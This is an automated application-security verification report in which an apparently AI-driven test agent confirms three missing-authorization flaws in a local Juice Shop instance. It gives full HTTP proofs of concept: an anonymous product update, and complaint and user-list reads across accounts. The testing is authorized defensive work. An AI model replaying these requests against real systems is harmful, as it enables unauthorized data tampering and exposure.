# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/results/juice-shop/standard/20261222-054836_dev_dfc2caa8/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../../../../../../results/juice-shop/standard/20261222-054836_dev_dfc2caa8/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-22 10:25 UTC · AppSec Verifier 0.1.0a1 (2123536c, 2026-12-22) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-22 10:25 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 3/3 scheduled findings started (100%) · 3/5 runs including variants
- **Test agent** 16 model calls · 112.59s · $0.3442 at API prices
- **Technical QA** 3 model calls · 22.35s · $0.1366 at API prices
- **Presentation** 6 model calls · 66.12s · $0.2137 at API prices
- **Evidence QA** 3 model calls · 7.04s · $0.1115 at API prices

## Summary

🟥 **3 verified** · 3 of 120 findings selected

**Confirmed by assessment severity** 1 high · 2 medium

**Coverage by category**

| Category | Selected | Tested | Verified | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- |
| Access control | 3 | 3 | 3 | 0 | 0 | 0 | 0 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit.

### Access control · 3 of 3 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (2 variants)** | [T-066](#t-066) · Product update route lacks authentication | 🟠 High | A request without a login changed a record that account-1 created; account-1's next read showed its marker. |
| 🟥 **Verified** | [T-114](#t-114) · Any authenticated user can list all complaints — server.ts:411 | **🟡 Medium → 🟠 High** | account-2 read the record that account-1 created, with its marker; without a login the marker did not show. |
| 🟥 **Verified (2 variants)** | [T-137](#t-137) · Any authenticated user can list all accounts — routes/authenticatedUsers.ts:12 | 🟡 Medium | A normal account got the same answer as the privileged account. |

🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

Ratings changed after verification: [T-114](#t-114) confirmed with a checked proof: likelihood Medium → High, severity Medium → High.

## Tested findings

### Access control

<a id="t-066"></a>
#### 🟥 T-066 · Product update route lacks authentication

**Verified** · confidence medium · 🟠 High, unchanged

**What the test showed:** A request without a login changed a record that account-1 created; account-1's next read showed its marker.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Tested on a resource account-1 created and a request without a login wrote to; the record with the markers stays on the target.

[test details](#details-t-066)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2026-12-22 10:27 UTC | [F-066](../../../../../../results/juice-shop/standard/20261222-054836_dev_dfc2caa8/appsec-assessment-juice-shop-standard.html#t-066) |

**What the test showed:** Missing authorization, because a request without login changed the record that account-1 created.

- ✓ **Access shown:** without login got the answer (step 4).
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-066; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** cited requests only, on a resource account-1 created and a request without a login wrote to; the record with the markers stays on the target
- **Deviation:** the owner created its own test resource with POST /api/Products, a route the assessment names for this resource outside this finding (VER-043).
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /api/Products` | account-1 | 201, 267 bytes |
| **3** | `GET /api/Products/57` | account-1 | 200, 267 bytes |
| **4** | `PUT /api/Products/57` | anonymous | 200, 267 bytes |
| **5** | `GET /api/Products/57` | account-1 | 200, 267 bytes |

##### Evidence images

![Evidence image evidence/T-066-160be8be6e83c01a-product-update-route-lacks-authentication-http-1.png](evidence/T-066-160be8be6e83c01a-product-update-route-lacks-authentication-http-1.png)

![Evidence image evidence/T-066-160be8be6e83c01a-product-update-route-lacks-authentication-http-2.png](evidence/T-066-160be8be6e83c01a-product-update-route-lacks-authentication-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-066-160be8be6e83c01a-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An unauthenticated PUT request to /api/Products/57 changed the product's description to an attacker-chosen value, and the owner's own read afterward confirmed the change took effect — proving the update route requires no login.
```

**Normal request · step 2** · `POST /api/Products` as account-1 → 201, 267 bytes

```text
Test agent: Owner (account-1) creates a test product
```

```http
POST /api/Products HTTP/1.1

{"name":"test-product-vrf91935c87","description":"vrf91935c87e744d821","price":1}

HTTP/1.1 201 Created
location: /api/Products/57
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"test-product-vrf91935c87","description":"vrf91935c87e744d821","price":1,"updatedAt":"2026-12-22T10:26:15.696Z","createdAt":"2026-12-22T10:26:15.696Z","deluxePrice":null,"image":null,"alternateImages":null,"deletedAt":null}}
```

**Normal request · step 3** · `GET /api/Products/57` as account-1 → 200, 267 bytes

```text
Test agent: Owner reads back the product, confirming initial marker
```

```http
GET /api/Products/57 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"test-product-vrf91935c87","description":"vrf91935c87e744d821","price":1,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-22T10:26:15.696Z","updatedAt":"2026-12-22T10:26:15.696Z","deletedAt":null}}
```

**Attack · step 4** · `PUT /api/Products/57` as anonymous → 200, 267 bytes

```text
Test agent: Unauthenticated PUT changes the product's description
⟦PUT /api/Products/57⟧: no authentication header or cookie sent
⟦"description":"vrf91935c87d398f6fa"⟧: attacker's new value accepted
```

```http
⟦PUT /api/Products/57⟧ HTTP/1.1

{"description":"vrf91935c87d398f6fa"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"test-product-vrf91935c87",⟦"description":"vrf91935c87d398f6fa"⟧,"price":1,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-22T10:26:15.696Z","updatedAt":"2026-12-22T10:26:27.124Z","deletedAt":null}}
```

**Outcome · step 5** · `GET /api/Products/57` as account-1 → 200, 267 bytes

```text
Test agent: Owner's follow-up read shows the attacker's change persisted
⟦"description":"vrf91935c87d398f6fa"⟧: change persisted when owner reads it back
```

```http
GET /api/Products/57 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"test-product-vrf91935c87",⟦"description":"vrf91935c87d398f6fa"⟧,"price":1,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-22T10:26:15.696Z","updatedAt":"2026-12-22T10:26:27.124Z","deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Products/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — A request without a login changed a record that account-1 created; account-1's next read showed its marker.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Products/:id

the agent said: "PUT /api/Products/:id lacks auth; an unauthenticated caller can change a product created by account-1."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-066-160be8be6e83c01a-exchanges.json`, `evidence/T-066-160be8be6e83c01a-poc.har`, `evidence/T-066-160be8be6e83c01a-product-update-route-lacks-authentication-http-1.png`, `evidence/T-066-160be8be6e83c01a-product-update-route-lacks-authentication-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🟠 High, unchanged | CWE-862 · access control | [F-066](../../../../../../results/juice-shop/standard/20261222-054836_dev_dfc2caa8/appsec-assessment-juice-shop-standard.html#t-066) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `server.ts|CWE-862`

<a id="t-114"></a>
#### 🟥 T-114 · Any authenticated user can list all complaints — server.ts:411

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟡 Medium → 🟠 High** | CWE-862 · access control | clear | 2026-12-22 10:28 UTC | [F-114](../../../../../../results/juice-shop/standard/20261222-054836_dev_dfc2caa8/appsec-assessment-juice-shop-standard.html#t-114) |

**What the test showed:** Missing authorization, because account-2 reads the record that account-1 created.

- ✓ **Access shown:** account-2 got the answer of step 5, identical as compared in code (step 7).
- ✓ **Control:** without login: 401 (step 6), so the resource is not open to everyone.
- ✓ **Rule:** Only the account that owns the record may read or change it. Source: assumed by the Verifier for finding T-114; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** Tested on a resource account-1 created; the record with the marker stays on the target.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity Medium → High.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **4** | `POST /api/Complaints` | account-1 | 201, 172 bytes |
| **5** | `GET /api/Complaints` | account-1 | 200, 364 bytes |
| **6** | `GET /api/Complaints` | anonymous | 401, 972 bytes |
| **7** | `GET /api/Complaints` | account-2 | 200, 364 bytes |

##### Evidence images

![Evidence image evidence/T-114-any-authenticated-user-can-list-all-complaints-http-1.png](evidence/T-114-any-authenticated-user-can-list-all-complaints-http-1.png)

![Evidence image evidence/T-114-any-authenticated-user-can-list-all-complaints-http-2.png](evidence/T-114-any-authenticated-user-can-list-all-complaints-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-114-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: account-1 created a complaint marked vrfaf062ca8f55175e4. GET /api/Complaints as account-1 returned it alongside another user's complaint (UserId 3). The same GET without credentials was rejected (401), but account-2, a different authenticated account, received the exact same unfiltered list including both complaints, proving the endpoint does not filter by caller's UserId.
```

**Normal request · step 4** · `POST /api/Complaints` as account-1 → 201, 172 bytes

```text
Test agent: account-1 creates a complaint containing the marker
```

```http
POST /api/Complaints HTTP/1.1

{"message":"vrfaf062ca8f55175e4","customerId":1}

HTTP/1.1 201 Created
location: /api/Complaints/2
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":2,"message":"vrfaf062ca8f55175e4","updatedAt":"2026-12-22T10:27:51.268Z","createdAt":"2026-12-22T10:27:51.268Z","UserId":null,"file":null}}
```

**Normal request · step 5** · `GET /api/Complaints` as account-1 → 200, 364 bytes

```text
Test agent: account-1 reads the complaints list, sees its own and another user's complaint
```

```http
GET /api/Complaints HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"UserId":3,"id":1,"message":"I'll build my own eCommerce business! With Black Jack! And Hookers!","file":null,"createdAt":"2026-12-22T10:25:49.958Z","updatedAt":"2026-12-22T10:25:49.958Z"},{"UserId":null,"id":2,"message":"vrfaf062ca8f55175e4","file":null,"createdAt":"2026-12-22T10:27:51.268Z","updatedAt":"2026-12-22T10:27:51.268Z"}]}
```

**Control · step 6** · `GET /api/Complaints` as anonymous → 401, 972 bytes

```text
Test agent: same request without any credentials is rejected
```

```http
GET /api/Complaints HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

UnauthorizedError: No Authorization header was found
```

**Attack · step 7** · `GET /api/Complaints` as account-2 → 200, 364 bytes

```text
Test agent: a different authenticated account (account-2) gets the identical unfiltered list
⟦vrfaf062ca8f55175e4⟧: account-1's complaint visible to account-2
⟦"UserId":3,"id":1⟧: another user's complaint also visible
```

```http
GET /api/Complaints HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{⟦"UserId":3,"id":1⟧,"message":"I'll build my own eCommerce business! With Black Jack! And Hookers!","file":null,"createdAt":"2026-12-22T10:25:49.958Z","updatedAt":"2026-12-22T10:25:49.958Z"},{"UserId":null,"id":2,"message":"⟦vrfaf062ca8f55175e4⟧","file":null,"createdAt":"2026-12-22T10:27:51.268Z","updatedAt":"2026-12-22T10:27:51.268Z"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Complaints` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — account-2 read the record that account-1 created, with its marker; without a login the marker did not show.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Complaints

the agent said: "A normal account's complaint should only be visible to that account; GET /api/Complaints returns all complaints instead of filtering by UserId."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-114-exchanges.json`, `evidence/T-114-poc.har`, `evidence/T-114-any-authenticated-user-can-list-all-complaints-http-1.png`, `evidence/T-114-any-authenticated-user-can-list-all-complaints-http-2.png` · [test details](#details-t-114)

<a id="t-137"></a>
#### 🟥 T-137 · Any authenticated user can list all accounts — routes/authenticatedUsers.ts:12

**Verified** · confidence medium · 🟡 Medium, unchanged

**What the test showed:** A normal account got the same answer as the privileged account.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. The access comparison and its expected restriction are recorded separately.

[test details](#details-t-137)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟡 Medium, unchanged | CWE-862 · access control | clear | 2026-12-22 10:29 UTC | [F-137](../../../../../../results/juice-shop/standard/20261222-054836_dev_dfc2caa8/appsec-assessment-juice-shop-standard.html#t-137) |

**What the test showed:** Missing authorization, because account-1 gets the same answer from GET /rest/user/authentication-details as the privileged account admin-1.

- ✓ **Access shown:** account-1 got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** without login: 401 (step 5), so the resource is not open to everyone.
- ✓ **Rule:** Only a privileged account may use the function. Source: assumed by the Verifier for finding T-137; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** cited requests only; the access comparison and its expected restriction are recorded separately
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/user/authentication-details` | admin-1 | 200, 8953 bytes |
| **3** | `GET /rest/user/authentication-details` | account-1 | 200, 8953 bytes |
| **4** | `GET /rest/user/authentication-details` | account-2 | 200, 8953 bytes |
| **5** | `GET /rest/user/authentication-details` | anonymous | 401, 972 bytes |
| **6** | `GET /rest/user/vrf357305cc49d19432` | anonymous | 500, 2460 bytes |

##### Evidence images

![Evidence image evidence/T-137-da945986f27c954e-any-authenticated-user-can-list-all-accounts-http-1.png](evidence/T-137-da945986f27c954e-any-authenticated-user-can-list-all-accounts-http-1.png)

![Evidence image evidence/T-137-da945986f27c954e-any-authenticated-user-can-list-all-accounts-http-2.png](evidence/T-137-da945986f27c954e-any-authenticated-user-can-list-all-accounts-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-137-da945986f27c954e-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 5, which is not an exact quote from its recorded answer; the excerpt of step 6, whose answer is withheld or not kept.

```text
Test agent's account: A normal authenticated user (account-1, account-2) requesting GET /rest/user/authentication-details gets a response identical in size (8953 bytes, status 200) to the admin's response, showing the endpoint returns the full account list to any authenticated user regardless of role. Without credentials the same endpoint is rejected (401), and a random sibling path returns a server error, confirming …
```

**Control · step 2** · `GET /rest/user/authentication-details` as admin-1 → 200, 8953 bytes

```text
Test agent: Admin account requests the authentication-details endpoint
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /rest/user/authentication-details` as account-1 → 200, 8953 bytes

```text
Test agent: Normal account-1 requests the same endpoint and gets the same response size as admin
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 4** · `GET /rest/user/authentication-details` as account-2 → 200, 8953 bytes

```text
Test agent: Normal account-2 requests the same endpoint and also matches admin's response
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 5** · `GET /rest/user/authentication-details` as anonymous → 401, 972 bytes

```text
Test agent: Unauthenticated request to the same endpoint is rejected
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8
```

**Control · step 6** · `GET /rest/user/vrf357305cc49d19432` as anonymous → 500, 2460 bytes

```text
Test agent: Unauthenticated request to an unrelated random path does not behave the same way
```

```http
GET /rest/user/vrf357305cc49d19432 HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/user/authentication-details` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — A normal account got the same answer as the privileged account.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/user/authentication-details
Responses  crafted 200, 8953 B · 401, 972 B · 500, 2460 B

the agent said: "A normal authenticated account can access the authentication-details endpoint and receive the same full user list as the admin, including other accounts' data."
```

</details>

Cross-run key `routes/authenticatedusers.ts|CWE-862` · files: `evidence/T-137-da945986f27c954e-exchanges.json`, `evidence/T-137-da945986f27c954e-poc.har`, `evidence/T-137-da945986f27c954e-any-authenticated-user-can-list-all-accounts-http-1.png`, `evidence/T-137-da945986f27c954e-any-authenticated-user-can-list-all-accounts-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🟡 Medium, unchanged | CWE-862 · access control | [F-137](../../../../../../results/juice-shop/standard/20261222-054836_dev_dfc2caa8/appsec-assessment-juice-shop-standard.html#t-137) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/authenticatedusers.ts|CWE-862`

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-066"></a>
<details>
<summary>T-066 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Products/:id
  hypothesis: PUT /api/Products/:id lacks auth; an unauthenticated caller can change a product created by account-1.
```

**Test agent's explanation** (not proof)

```text
Unauthenticated PUT /api/Products/57 (no role) succeeded and changed the owner's product description to second_marker, as confirmed by the owner's subsequent GET returning the updated value. This shows PUT /api/Products/:id lacks any authentication/authorization check, allowing arbitrary unauthenticated modification of any product record.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). account-1 created product 57 with marker description, establishing ownership.
QA interpretation from review 1. Step 4 (observed). Unauthenticated PUT to /api/Products/57 succeeded (200) and changed description to second_marker.
QA interpretation from review 1. Step 5 (observed). Owner's subsequent GET confirms the persisted change, proving the anonymous write took effect and was not merely echoed.
```

</details>
<details>
<summary>T-066 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-066: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-066-160be8be6e83c01a-product-update-route-lacks-authentication-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-114"></a>
<details>
<summary>T-114: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /api/Complaints
  hypothesis: A normal account's complaint should only be visible to that account; GET /api/Complaints returns all
    complaints instead of filtering by UserId.
```

**Test agent's explanation** (not proof)

```text
POST created a complaint with marker as account-1 (no UserId filter, appended as null). GET /api/Complaints as account-1 returned both the system complaint (UserId 3) and the marker complaint. Unauthenticated GET was rejected (401), establishing the route requires sign-in. GET as account-2, a different normal account, returned the identical full list including account-1's marker complaint and the other user's (UserId 3) complaint - proving the endpoint is not filtered per-caller and any authenticated user can list all complaints.
```

**Other observations** (not verified)

```text
Complaint UserId was null on creation rather than the creator's id, consistent with the missing appendUserId-style filtering noted in the finding.
Own test record: created with POST /api/Complaints, declared in server.ts, a request outside this finding's file (VER-008).
Derived request: POST /api/Complaints, resolved from the source for the write the agent sends or names. Reason: server.ts:412 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (observed). account-1 GET returns its own marker complaint plus a pre-existing complaint (UserId 3) belonging to another user, showing no per-caller filtering even for the creating account.
QA interpretation from review 1. Step 7 (observed). account-2, a different authenticated normal account, retrieves the identical full list including account-1's marker complaint, confirming the endpoint discloses other users' complaint records to any authenticated caller.
QA interpretation from review 1. Step 6 (observed). Unauthenticated GET is rejected with 401, establishing the route does require sign-in but performs no further per-user scoping beyond that.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-114-any-authenticated-user-can-list-all-complaints-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-137"></a>
<details>
<summary>T-137 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/user/authentication-details
  hypothesis: A normal authenticated account can access the authentication-details endpoint and receive the same
    full user list as the admin, including other accounts' data.
```

**Test agent's explanation** (not proof)

```text
account-1, account-2, and admin-1 all receive identical 200 responses (length 8953) from GET /rest/user/authentication-details, while unauthenticated access is rejected with 401 and a random comparable path returns 500. This confirms a normal low-privilege account gets the identical full response that the privileged admin account gets, proving the endpoint lacks a role check and any authenticated user can list all accounts.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). Admin-1 receives 200 with length 8953 for GET /rest/user/authentication-details.
QA interpretation from review 1. Step 3 (observed). Account-1 (non-admin) receives identical 200/length 8953 response, matching admin's result.
QA interpretation from review 1. Step 4 (observed). Account-2 (non-admin) also receives identical 200/length 8953, corroborating lack of role differentiation.
QA interpretation from review 1. Step 5 (observed). Unauthenticated request returns 401, confirming the endpoint requires a token but performs no further role check, consistent with the finding.
```

</details>
<details>
<summary>T-137 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-137: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-137-da945986f27c954e-any-authenticated-user-can-list-all-accounts-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>
